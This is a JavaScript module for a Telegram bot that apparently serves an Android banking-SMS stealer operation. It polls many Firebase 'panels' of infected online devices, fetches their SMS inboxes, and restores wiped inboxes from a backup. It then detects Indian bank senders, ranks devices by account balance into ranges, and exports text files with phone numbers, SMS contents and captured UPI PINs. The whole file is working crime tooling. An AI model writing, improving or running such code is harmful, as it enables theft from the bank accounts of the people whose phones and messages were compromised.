import { Markup } from 'telegraf';
import { fetchPanelDevices, normalizeFirebaseUrl } from './panelCore.mjs';
import { mapPoolWithTimeout } from './pool.mjs';
import {
  processBankMessages,
  formatSmsWhen,
  maxMoneyInText,
} from './bankSms.mjs';
import { tryRestoreInboxIfEmpty } from './messageRestore.mjs';

const DEFAULT_PANEL_PARALLEL = 32;
const DEVICE_BATCH = 6;
const SMS_LIMIT = 700;
const MAX_ONLINE_PER_PANEL = Math.max(
  3,
  Math.min(30, parseInt(process.env.BANKCONNECT_MAX_ONLINE_PER_PANEL || '10', 10) || 10)
);
const PANEL_ITEM_MS = Math.max(15_000, parseInt(process.env.BANKCONNECT_PANEL_MS || '35000', 10) || 35_000);
const RESTORE_EMPTY_INBOX = process.env.BANKCONNECT_RESTORE !== '0';
const DAYS = 30;

const BANK_RULES = [
  { label: 'PNB', re: /PNB|PNBSMS|PNBANK|PUNJAB\s*NATIONAL/i },
  { label: 'Bank of Baroda', re: /BARODA|BARBNK|BOB-|\bBOB\b|BANK\s*OF\s*BARODA/i },
  { label: 'SBI', re: /SBI|SBIPSG|SBICRD|ONLINESBI|STATE\s*BANK/i },
  { label: 'HDFC', re: /HDFC|HDFCBK|HDFCBN/i },
  { label: 'ICICI', re: /ICICI|ICICIB|ICICIT/i },
  { label: 'Axis Bank', re: /AXIS|UTIBBK|AXISBK/i },
  { label: 'Kotak', re: /KOTAK|KMBL|KOTAKB/i },
  { label: 'Canara Bank', re: /CANARA|CANBNK|CANBK/i },
  { label: 'Bank of India', re: /BANK\s*OF\s*INDIA|\bBOI\b|BOIIND/i },
  { label: 'Union Bank', re: /UNION\s*BANK|UNIONB|UBINBK/i },
  { label: 'Yes Bank', re: /YES\s*BANK|YESBNK|YESB/i },
  { label: 'IDFC First Bank', re: /IDFC|IDFCFB|IDFCBK/i },
  { label: 'Federal Bank', re: /FEDERAL|FEDBNK|FEDBANK/i },
  { label: 'RBL Bank', re: /RBL|RBLBNK|RBLBKL/i },
  { label: 'Indian Bank', re: /INDIAN\s*BANK|INDBNK|INDIANB/i },
  { label: 'IOB', re: /IOB|IOBBNK|IOBBK|INDIAN\s*OVERSEAS/i },
  { label: 'UCO Bank', re: /UCO|UCOBNK|UCOBK/i },
  { label: 'Central Bank', re: /CENTRAL\s*BANK|CENTBK|CENBNK/i },
  { label: 'IndusInd Bank', re: /INDUSIND|INDB/i },
  { label: 'AU Bank', re: /AU\s*BANK|AUBANK/i },
  { label: 'Bandhan Bank', re: /BANDHAN|BANDHN/i },
  { label: 'Karnataka Bank', re: /KARNATAKA\s*BANK|KARBK/i },
  { label: 'Karur Vysya', re: /KARUR|KVBL|KVB\b/i },
  { label: 'IDBI Bank', re: /IDBI|IDBIBK/i },
  { label: 'India Post Bank', re: /IPPB|IPBMSG|POST\s*OFFICE/i },
  { label: 'Airtel Payments', re: /AIRTEL\s*PAY|AIRPAY|AIRBNK/i },
  { label: 'Paytm Payments', re: /PAYTM|PYTM/i },
  { label: 'PhonePe', re: /PHONEPE|PHONPE/i },
];

function senderShortcut(sender) {
  const raw = String(sender || '').trim();
  if (!raw || raw === '?') return 'Bank SMS';
  const parts = raw.split('-').filter(Boolean);
  const core = (parts.length >= 2 ? parts[1] : parts[0] || raw).trim();
  if (core.length >= 3) return core.length > 24 ? core.slice(0, 24) : core;
  return raw.length > 24 ? raw.slice(0, 24) : raw;
}

export function detectBankLabel(sender, text) {
  const blob = `${sender || ''} ${text || ''}`;
  for (const { label, re } of BANK_RULES) {
    if (re.test(blob)) return label;
  }
  const s = String(sender || '')
    .replace(/^[^-]+-/, '')
    .replace(/-.*$/, '')
    .trim();
  if (s.length >= 4 && /^[A-Z0-9]+$/i.test(s) && !/^\d+$/.test(s)) {
    return s.toUpperCase();
  }
  if (/bank|neft|imps|rtgs|upi|a\/c|acct/i.test(blob)) return senderShortcut(sender);
  return '';
}

async function fetchDeviceMessages(device, limit = SMS_LIMIT) {
  const base = normalizeFirebaseUrl(device.panelUrl);
  const path = `${base}/messages/${encodeURIComponent(device.id)}.json`;
  const authKey = device.panelKey?.trim();
  const timeoutMs = 5500;

  const getJson = async url => {
    const ctrl = new AbortController();
    const timer = setTimeout(() => ctrl.abort(), timeoutMs);
    try {
      const res = await fetch(url, {
        signal: ctrl.signal,
        headers: { Accept: 'application/json' },
      });
      clearTimeout(timer);
      if (!res.ok) return null;
      const data = await res.json();
      if (data?.error) return null;
      return data;
    } catch {
      clearTimeout(timer);
      return null;
    }
  };

  const params = new URLSearchParams({ orderBy: '"$key"', limitToLast: String(limit) });
  if (authKey) params.set('auth', authKey);
  let data = await getJson(`${path}?${params}`);
  if (!data) {
    const qs = authKey ? `?${new URLSearchParams({ auth: authKey })}` : '';
    data = await getJson(`${path}${qs}`);
  }
  return data;
}

function balanceFromSms(m) {
  let bal = Math.max(m.avlAmount || 0, m.txnAmount || 0);
  if (/avl\s*bal|available\s+bal/i.test(m.text)) {
    bal = Math.max(bal, maxMoneyInText(m.text));
  }
  return bal;
}

const DEVICE_WORK_MS = 12_000;

async function scanDeviceForConnectionInner(device, restoreStats) {
  let data = await fetchDeviceMessages(device);
  let { bankSms } = processBankMessages(data, DAYS);
  if (!bankSms.length && RESTORE_EMPTY_INBOX) {
    const keyN = data && typeof data === 'object' ? Object.keys(data).length : 0;
    if (keyN <= 8) {
      const panel = { url: device.panelUrl, key: device.panelKey || '' };
      const r = await tryRestoreInboxIfEmpty(panel, device.id, data);
      if (r.restored > 0) {
        restoreStats.restored += r.restored;
        restoreStats.devices++;
        data = await fetchDeviceMessages(device);
        bankSms = processBankMessages(data, DAYS).bankSms;
      }
    }
  }
  let best = null;
  for (const m of bankSms) {
      const bank = detectBankLabel(m.sender, m.text) || senderShortcut(m.sender);
      let balance = balanceFromSms(m);
      if (balance <= 0) balance = maxMoneyInText(m.text);
      if (balance <= 0 && !/avl\s*bal|credit|debit|credited|debited|neft|imps|rtgs/i.test(m.text)) continue;
      if (!best || balance > best.balance) {
        best = {
          deviceId: device.id,
          panelUrl: normalizeFirebaseUrl(device.panelUrl),
          panelName: device.panelName || '',
          phone: device.phone || '—',
          status: device.status ? 'Online' : 'Offline',
          bank,
          balance,
          sender: m.sender || '—',
          time: formatSmsWhen(m.ts, m.time),
          ts: m.ts || 0,
          smsText: m.text,
          hasPin: device.hasPin,
          pinValue: device.pinValue || '',
        };
      }
    }
  return best;
}

async function scanDeviceForConnection(device, restoreStats) {
  try {
    return await Promise.race([
      scanDeviceForConnectionInner(device, restoreStats),
      new Promise(resolve => setTimeout(() => resolve(null), DEVICE_WORK_MS)),
    ]);
  } catch {
    return null;
  }
}

function bucketBalance(bal) {
  if (bal < 5000) return 'under5k';
  if (bal < 10000) return '5k-10k';
  if (bal < 20000) return '10k-20k';
  if (bal < 50000) return '20k-50k';
  if (bal < 100000) return '50k-100k';
  return '100k+';
}

const BUCKET_LABELS = {
  '5k-10k': '5k – 10k',
  '10k-20k': '10k – 20k',
  '20k-50k': '20k – 50k',
  '50k-100k': '50k – 100k',
  '100k+': '100k+',
  under5k: 'Under 5k',
};

function buildScanResult(connections, panels, panelsWithBank, restoreStats, onlineTotal, onlineSmsScanned, timedOut, t0, extra = {}) {
  const byBank = new Map();
  const buckets = {
    '5k-10k': 0,
    '10k-20k': 0,
    '20k-50k': 0,
    '50k-100k': 0,
    '100k+': 0,
    under5k: 0,
  };
  let over5k = 0;
  for (const c of connections) {
    byBank.set(c.bank, (byBank.get(c.bank) || 0) + 1);
    const b = bucketBalance(c.balance);
    buckets[b]++;
    if (c.balance >= 5000) over5k++;
  }
  const banks = [...byBank.entries()].sort((a, b) => b[1] - a[1]);
  return {
    connections,
    banks: banks.map(([name]) => name),
    byBank,
    stats: {
      onlineTotal,
      onlineSmsScanned,
      maxOnlinePerPanel: MAX_ONLINE_PER_PANEL,
      panelsTimedOut: timedOut,
      panelsTotal: panels.length,
      panelsWithBank: panelsWithBank.size,
      connectionCount: connections.length,
      over5k,
      buckets,
      bankKindCount: banks.length,
      elapsed: (Date.now() - t0) / 1000,
      smsRestored: restoreStats.restored,
      inboxesRestored: restoreStats.devices,
      ...extra,
    },
  };
}

export async function runBankConnectionsScan(panels, onProgress, opts = {}) {
  const panelParallel = Math.max(
    20,
    Math.min(80, opts.panelParallel ?? DEFAULT_PANEL_PARALLEL)
  );
  const maxRunMs = Math.max(8 * 60_000, (opts.maxMinutes ?? 22) * 60_000);
  const deadline = Date.now() + maxRunMs;
  const shouldStop = () => Date.now() > deadline || opts.shouldAbort?.() === true;

  const t0 = Date.now();
  const connections = [];
  let onlineTotal = 0;
  let onlineSmsScanned = 0;
  let panelsDone = 0;
  const panelsWithBank = new Set();
  const restoreStats = { restored: 0, devices: 0, miss: 0 };

  const { timedOut } = await mapPoolWithTimeout(
    panels,
    panelParallel,
    async panel => {
      if (shouldStop()) return;
      try {
        let devices = [];
        try {
          devices = await fetchPanelDevices(panel);
        } catch {
          devices = [];
        }
        const allOnline = devices.filter(d => d.status);
        onlineTotal += allOnline.length;
        const online = allOnline.slice(0, MAX_ONLINE_PER_PANEL);
        onlineSmsScanned += online.length;

        for (let i = 0; i < online.length; i += DEVICE_BATCH) {
          if (shouldStop()) break;
          const chunk = online.slice(i, i + DEVICE_BATCH);
          const rows = await Promise.all(chunk.map(d => scanDeviceForConnection(d, restoreStats)));
          for (const r of rows) {
            if (!r) continue;
            connections.push(r);
            panelsWithBank.add(panel.url.toLowerCase());
          }
        }
      } finally {
        panelsDone++;
        const nearEnd = panelsDone >= panels.length - 30;
        if (panelsDone % 10 === 0 || nearEnd || panelsDone === panels.length) {
          onProgress?.({
            panelsDone,
            panelsTotal: panels.length,
            onlineTotal,
            connections: connections.length,
            smsRestored: restoreStats.restored,
          });
          opts.onSnapshot?.(
            buildScanResult(
              connections,
              panels,
              panelsWithBank,
              restoreStats,
              onlineTotal,
              onlineSmsScanned,
              0,
              t0,
              { partial: shouldStop() }
            )
          );
        }
      }
    },
    Math.min(PANEL_ITEM_MS, 28_000)
  );

  const aborted = shouldStop();
  return buildScanResult(
    connections,
    panels,
    panelsWithBank,
    restoreStats,
    onlineTotal,
    onlineSmsScanned,
    timedOut,
    t0,
    { aborted, panelsProcessed: panelsDone }
  );
}

export function buildConnectionsSummary(scan, sourceLabel = 'Panel list') {
  const s = scan.stats;
  const lines = [
    '━━━━━━━━━━━━━━━━━━━━',
 '🏦 BANK CONNECTIONS SCAN',
    '━━━━━━━━━━━━━━━━━━━━',
    '',
    `🟢 TOTAL ONLINE DEVICES: ${s.onlineTotal.toLocaleString('en-IN')}`,
    `   (SMS scan: ${(s.onlineSmsScanned ?? s.onlineTotal).toLocaleString('en-IN')} · max ${s.maxOnlinePerPanel ?? 10}/panel)`,
    `📄 Source: ${sourceLabel}`,
    '',
    `🌐 Total FBs: ${s.panelsTotal} | Live Bank FBs: ${s.panelsWithBank}`,
    `🔗 Bank Connections: ${s.connectionCount} | 5k+: ${s.over5k}`,
    ...(s.smsRestored
      ? [
          `♻️ SMS restore: ${s.inboxesRestored} devices · ${s.smsRestored} messages (ownerVault backup)`,
          '',
        ]
      : ['']),
    '💰 Balance ranges',
  ];
  for (const key of ['5k-10k', '10k-20k', '20k-50k', '50k-100k', '100k+', 'under5k']) {
    lines.push(`  ${BUCKET_LABELS[key]}: ${s.buckets[key]}`);
  }
  lines.push('');
  lines.push(`🏛 Banks (${s.bankKindCount}):`);
  const sorted = [...scan.byBank.entries()].sort((a, b) => b[1] - a[1]);
  for (const [name, count] of sorted.slice(0, 12)) {
    lines.push(`  ${name}: ${count}`);
  }
  if (sorted.length > 12) lines.push(`  … +${sorted.length - 12} more (buttons niche)`);
  lines.push('');
  lines.push(`⏱ ${s.elapsed.toFixed(0)}s`);
  lines.push('👇 Bank button tap — us bank ki .txt (kitni bar tap = utni file)');
  return lines.join('\n');
}

export function filterConnectionsByDays(records, days) {
  if (!days || days <= 0) return records;
  const cutoff = Date.now() - days * 86400000;
  return records.filter(r => {
    const ts = r.ts || 0;
    if (!ts) return true;
    return ts >= cutoff;
  });
}

export function buildDaysKeyboard(bankToken, label) {
  const short = String(label || 'Bank').slice(0, 40);
  return Markup.inlineKeyboard([
    [
      Markup.button.callback('📦 All time', `bc|d|${bankToken}|0`),
      Markup.button.callback('3 day', `bc|d|${bankToken}|3`),
    ],
    [
      Markup.button.callback('7 day', `bc|d|${bankToken}|7`),
      Markup.button.callback('15 day', `bc|d|${bankToken}|15`),
    ],
    [Markup.button.callback('30 day', `bc|d|${bankToken}|30`)],
    [Markup.button.callback('« Bank list', 'bc|back')],
  ]);
}

const MAX_BANK_BUTTONS = 40;

export function buildConnectionsKeyboard(bankNames, byBank) {
  const rows = [];
  const pair = [];
  const list = bankNames.slice(0, MAX_BANK_BUTTONS);
  list.forEach((name, i) => {
    const n = byBank?.get(name) ?? 0;
    let label = `${name} (${n})`;
    if (label.length > 28) label = `${name.slice(0, 14)}… (${n})`;
    pair.push(Markup.button.callback(label, `bc|i|${i}`));
    if (pair.length === 2) {
      rows.push([...pair]);
      pair.length = 0;
    }
  });
  if (pair.length) rows.push(pair);
  if (bankNames.length > MAX_BANK_BUTTONS) {
    rows.push([
      Markup.button.callback(`📋 +${bankNames.length - MAX_BANK_BUTTONS} bank (All TXT use karo)`, 'bc|all'),
    ]);
  }
  rows.push([Markup.button.callback('📦 All (sare bank)', 'bc|all')]);
  return Markup.inlineKeyboard(rows);
}

function fmtInr(n) {
  if (!n || !Number.isFinite(n)) return '—';
  return `₹${n.toLocaleString('en-IN', { maximumFractionDigits: 2 })}`;
}

export function buildConnectionsTxt(records, title) {
  const gen = new Date().toLocaleString('en-IN', { hour12: true, timeZone: 'Asia/Kolkata' });
  const lines = [
    `${title}`,
    `Generated: ${gen}`,
    `Records: ${records.length}`,
    '',
  ];
  records.forEach((c, idx) => {
    lines.push('─────────────────────');
    if (records.length > 1) lines.push(`#${idx + 1}`);
    lines.push(`Device: ${c.deviceId}`);
    lines.push(`Status: ${c.status}`);
    lines.push(`Balance: ${fmtInr(c.balance)}`);
    lines.push(`Bank: ${c.bank}`);
    lines.push(`Sender: ${c.sender}`);
    lines.push(`Time: ${c.time}`);
    lines.push(`FB: ${c.panelUrl}`);
    if (c.phone && c.phone !== '—') lines.push(`Phone: ${c.phone}`);
    if (c.hasPin && c.pinValue) lines.push(`UPI PIN: ${c.pinValue}`);
    else if (c.hasPin) lines.push('UPI PIN: YES');
    lines.push('');
    lines.push(c.smsText);
    lines.push('');
  });
  return lines.join('\n');
}

export function filterConnectionsByBank(connections, bankName) {
  return connections.filter(c => c.bank === bankName);
}

export function dayLabel(days) {
  if (!days) return 'All time';
  return `Last ${days} day(s)`;
}